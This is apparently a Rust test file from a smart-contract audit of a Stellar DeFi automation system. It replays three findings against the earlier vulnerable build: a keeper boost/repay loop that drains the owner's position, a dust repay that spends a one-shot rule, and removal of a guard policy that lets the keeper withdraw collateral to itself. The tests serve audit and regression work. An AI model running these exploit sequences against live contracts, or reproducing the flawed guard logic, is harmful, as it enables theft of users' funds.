//! Second-pass findings replayed against the FIRST-PASS automation WASMs
//! (the build the 2026-11-12 first audit signed off), to show each attack
//! really worked there. The fixed contracts refuse the same moves
//! (second_pass.rs). Ignored by default — run with the saved first-pass
//! build:
//!
//!   SEIDAR_BASELINE_WASM_DIR=<dir with the 5 first-pass .wasm files> \
//!     cargo test --release -p seidar-automation-fork-tests baseline -- --ignored --nocapture
//!
//! First-pass GuardParams had no sell / buy / max_hf; `OldParams` mirrors it.

use crate::common::*;
use seidar_automation_iface::{BlendPoolClient, FlashLoan, Request, REQ_REPAY, REQ_SUPPLY_COLLATERAL, REQ_WITHDRAW_COLLATERAL};
use seidar_guard::{Action, Trigger};
use seidar_strategy::SeidarStrategyClient;
use soroban_sdk::{contracttype, token, vec, Address, IntoVal, Map, String, Val, Vec};
use stellar_accounts::smart_account::{ContextRuleType, Signer, SmartAccountClient};

const S7: i128 = 10_000_000;

/// The first-pass GuardParams (same field names and types).
#[contracttype]
#[derive(Clone, Debug)]
pub struct OldParams {
    pub action: Action,
    pub pool: Address,
    pub strategy: Address,
    pub router: Address,
    pub asset: Address,
    pub trigger: Trigger,
    pub min_hf: i128,
    pub max_amount: i128,
    pub max_fill: i128,
    pub min_rate: i128,
    pub account_id: u64,
    pub max_slippage_bps: u32,
    pub fee_bps: u32,
    pub max_oracle_age: u64,
    pub cooldown_ledgers: u32,
    pub one_shot: bool,
}

fn baseline() -> Option<Wasms> {
    let dir = std::env::var("SEIDAR_BASELINE_WASM_DIR").ok()?;
    let read = |n: &str| -> &'static [u8] {
        std::boxed::Box::leak(std::fs::read(std::format!("{dir}/{n}")).expect("baseline wasm").into_boxed_slice())
    };
    Some(Wasms {
        account: read("seidar_account.wasm"),
        guard: read("seidar_guard.wasm"),
        strategy: read("seidar_strategy.wasm"),
        receiver: read("seidar_automation_receiver.wasm"),
        router: read("seidar_router.wasm"),
    })
}

fn old(s: &Setup, action: Action, trigger: Trigger) -> OldParams {
    OldParams {
        action,
        pool: s.f.pool.clone(),
        strategy: s.strategy.clone(),
        router: s.f.aggregator.clone(),
        asset: s.f.usdc.clone(),
        trigger,
        min_hf: 0,
        max_amount: 0,
        max_fill: 0,
        min_rate: 0,
        account_id: 0,
        max_slippage_bps: 300,
        fee_bps: AUTOMATION_FEE_BPS,
        max_oracle_age: 3_600,
        cooldown_ledgers: 0,
        one_shot: false,
    }
}

fn install_old(s: &Setup, target: &Address, p: OldParams) -> u32 {
    let e = &s.f.e;
    e.mock_all_auths();
    let mut policies: Map<Address, Val> = Map::new(e);
    policies.set(s.guard.clone(), p.into_val(e));
    SmartAccountClient::new(e, &s.account)
        .add_context_rule(&ContextRuleType::CallContract(target.clone()), &String::from_str(e, "keeper"), &None, &vec![e, Signer::Delegated(s.keeper.clone())], &policies)
        .id
}

fn deadline(s: &Setup) -> u64 {
    s.f.e.ledger().timestamp() + 600
}
fn expiry(s: &Setup) -> u32 {
    s.f.e.ledger().sequence() + 12
}

fn protect(s: &Setup, rules: (u32, u32), bps: i128) -> Result<i128, std::string::String> {
    let e = &s.f.e;
    let withdraw = collateral_of(s, &s.f.xlm) * bps / 10_000;
    let quote = quote_out(s, withdraw, &vec![e, s.f.xlm.clone(), s.f.usdc.clone()]);
    let repay = quote * 985 / 1000;
    let requests: Vec<Request> = vec![e,
        Request { request_type: REQ_REPAY, address: s.f.usdc.clone(), amount: repay },
        Request { request_type: REQ_WITHDRAW_COLLATERAL, address: s.f.xlm.clone(), amount: withdraw + dust(s, &s.f.xlm) + 1 },
        Request { request_type: REQ_REPAY, address: s.f.xlm.clone(), amount: withdraw + dust(s, &s.f.xlm) },
    ];
    let flash = FlashLoan { contract: s.receiver.clone(), asset: s.f.xlm.clone(), amount: withdraw };
    e.set_auths(&flash_auths(s, flash, requests, &s.f.usdc, repay, rules));
    SeidarStrategyClient::new(e, &s.strategy)
        .try_protect(&s.account, &rules.0, &s.f.xlm, &withdraw, &s.f.usdc, &repay,
            &route(&s.f, Via::Aqua, &s.f.xlm, &s.f.usdc, withdraw), &(quote * 99 / 100), &deadline(s), &expiry(s))
        .map(|r| r.unwrap())
        .map_err(|err| std::format!("{err:?}"))
}

fn boost(s: &Setup, rules: (u32, u32), borrow: i128) -> Result<i128, std::string::String> {
    let e = &s.f.e;
    let out = quote_out(s, borrow, &vec![e, s.f.usdc.clone(), s.f.xlm.clone()]);
    let supply = out * 99 / 100;
    let flash = FlashLoan { contract: s.receiver.clone(), asset: s.f.usdc.clone(), amount: borrow };
    let requests = vec![e, Request { request_type: REQ_SUPPLY_COLLATERAL, address: s.f.xlm.clone(), amount: supply }];
    e.set_auths(&flash_auths(s, flash, requests, &s.f.xlm, supply, rules));
    SeidarStrategyClient::new(e, &s.strategy)
        .try_boost(&s.account, &rules.0, &s.f.usdc, &borrow, &s.f.xlm, &supply,
            &route(&s.f, Via::SoroswapSplit, &s.f.usdc, &s.f.xlm, borrow), &supply, &deadline(s), &expiry(s))
        .map(|r| r.unwrap())
        .map_err(|err| std::format!("{err:?}"))
}

/// The account's net value (oracle USD, 7 decimals): Blend collateral -
/// debt + wallet XLM and USDC.
fn net(s: &Setup) -> i128 {
    let e = &s.f.e;
    let oracle = BlendPoolClient::new(e, &s.f.pool).get_config().oracle;
    let px = |a: &Address| seidar_automation_iface::price(e, &oracle, a, 3_600).unwrap();
    let usd = |a: &Address, amt: i128| px(a) * amt / 10_000_000;
    let w = |a: &Address| token::Client::new(e, a).balance(&s.account);
    usd(&s.f.xlm, collateral_of(s, &s.f.xlm) + w(&s.f.xlm)) - usd(&s.f.usdc, debt_of(s, &s.f.usdc)) + usd(&s.f.usdc, w(&s.f.usdc))
}

/// B1: a repeating Repay (fires below 2.0) and a repeating Boost whose floor
/// (1.5) is below that trigger. The keeper boosts the position under the
/// repay trigger, repays it back over the boost trigger, and loops: every
/// turn pays two swaps' slippage and two automation fees out of the
/// position, with no market move at all.
#[test]
#[ignore]
fn baseline_repay_boost_loop_drains_the_position() {
    let Some(w) = baseline() else { return std::println!("SEIDAR_BASELINE_WASM_DIR not set: skipped") };
    let s = setup_position_with(20_000_0000000, 25_000_000, &w);
    let repay = install_old(&s, &s.f.pool, old(&s, Action::Repay, Trigger::HealthBelow(20 * S7 / 10)));
    let mut b = old(&s, Action::Boost, Trigger::HealthAbove(24 * S7 / 10));
    b.min_hf = 15 * S7 / 10;
    let boost_rule = install_old(&s, &s.f.pool, b);
    let usdc_rule = install_old(&s, &s.f.usdc, old(&s, Action::Approve, Trigger::Always));
    let xlm_rule = install_old(&s, &s.f.xlm, old(&s, Action::Approve, Trigger::Always));
    let start = net(&s);
    let mut turns = 0;
    let mut h = s.hf;
    for i in 0..2 {
        let debt = debt_of(&s, &s.f.usdc);
        // Borrow enough to land at ~1.8 (k ~ 0.69: XLM's c_factor x USDC's l_factor, net of the swap).
        let borrow = debt * (h - 18 * S7 / 10) / (18 * S7 / 10 - 69 * S7 / 100);
        let low = boost(&s, (boost_rule, xlm_rule), borrow).expect("boost under the repay trigger");
        let high = protect(&s, (repay, usdc_rule), 1_500).expect("repay back over the boost trigger");
        h = high;
        std::println!("turn {i}: boost -> {low}, repay -> {high}, net value {}", net(&s));
        assert!(low < 20 * S7 / 10 && high > 24 * S7 / 10);
        turns += 1;
    }
    let end = net(&s);
    std::println!("FIRST PASS: {turns} keeper loops, net value {start} -> {end} (lost {} USD, 7 dec)", start - end);
    assert!(end < start, "the loop costs the owner");
}

/// B4: a one-shot repay-on-price with no target. A dust repay (0.1% of the
/// collateral) satisfies "health rose" and spends the owner's single-use
/// rule; the real repay is then refused.
#[test]
#[ignore]
fn baseline_dust_repay_spends_a_one_shot_rule() {
    let Some(w) = baseline() else { return std::println!("SEIDAR_BASELINE_WASM_DIR not set: skipped") };
    let s = setup_position_with(20_000_0000000, 16_000_000, &w);
    let px = oracle_cross(&s, &s.f.xlm, &s.f.usdc);
    let mut p = old(&s, Action::Repay, Trigger::PriceBelow(price_cond(&s.f.xlm, &s.f.usdc, px * 105 / 100)));
    p.one_shot = true;
    let rule = install_old(&s, &s.f.pool, p);
    let usdc_rule = install_old(&s, &s.f.usdc, old(&s, Action::Approve, Trigger::Always));
    let dust_after = protect(&s, (rule, usdc_rule), 10).expect("dust repay accepted");
    let real = protect(&s, (rule, usdc_rule), 1_800);
    std::println!("FIRST PASS: dust repay 1.6 -> {dust_after}; the real repay: {real:?}");
    assert!(real.is_err(), "the one-shot rule is spent by the dust repay");
}

/// B6: the first-pass account let the owner (or a front end that tricks
/// them) remove a keeper rule's only policy — the guard — leaving the
/// keeper's signer unconstrained on the pool: it withdraws the collateral
/// to itself.
#[test]
#[ignore]
fn baseline_removing_the_guard_frees_the_keeper() {
    let Some(w) = baseline() else { return std::println!("SEIDAR_BASELINE_WASM_DIR not set: skipped") };
    let s = setup_position_with(20_000_0000000, 25_000_000, &w);
    let e = &s.f.e;
    let rule = install_old(&s, &s.f.pool, old(&s, Action::Repay, Trigger::HealthBelow(20 * S7 / 10)));
    let sa = SmartAccountClient::new(e, &s.account);
    e.mock_all_auths();
    let pid = sa.get_policy_id(&s.guard);
    sa.remove_policy(&rule, &pid);
    let take = collateral_of(&s, &s.f.xlm) / 2;
    let requests: Vec<Request> = vec![e, Request { request_type: REQ_WITHDRAW_COLLATERAL, address: s.f.xlm.clone(), amount: take }];
    let root = invocation(&s.f.pool, "submit", std::vec![sv(e, s.account.clone()), sv(e, s.account.clone()), sv(e, s.keeper.clone()), sv(e, requests.clone())], std::vec![]);
    e.set_auths(&keeper_auths(e, &s.account, &s.keeper, vec![e, rule], root));
    let before = token::Client::new(e, &s.f.xlm).balance(&s.keeper);
    BlendPoolClient::new(e, &s.f.pool).submit(&s.account, &s.account, &s.keeper, &requests);
    let got = token::Client::new(e, &s.f.xlm).balance(&s.keeper) - before;
    std::println!("FIRST PASS: keeper withdrew {got} stroops of XLM to itself after remove_policy");
    assert!(got > 0);
}
